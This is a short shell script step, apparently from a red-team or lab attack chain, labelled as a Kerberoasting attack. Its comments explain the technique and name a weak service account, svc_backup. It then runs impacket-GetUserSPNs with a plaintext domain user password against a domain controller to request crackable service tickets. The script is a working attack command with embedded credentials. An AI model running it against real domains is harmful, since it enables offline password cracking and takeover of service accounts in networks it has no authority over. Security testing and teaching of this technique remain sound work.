# Attack 3: Kerberoasting (T1558.003)
# Any user may ask for a ticket to any service, and part of that ticket is encrypted with the
# password of the service's account. This takes one for every service. svc_backup has an easy
# password, which would now be guessed offline.
set -x
impacket-GetUserSPNs 'corp.internal/rohan.mehta:Winter@2026' -dc-ip 10.10.10.10 -request
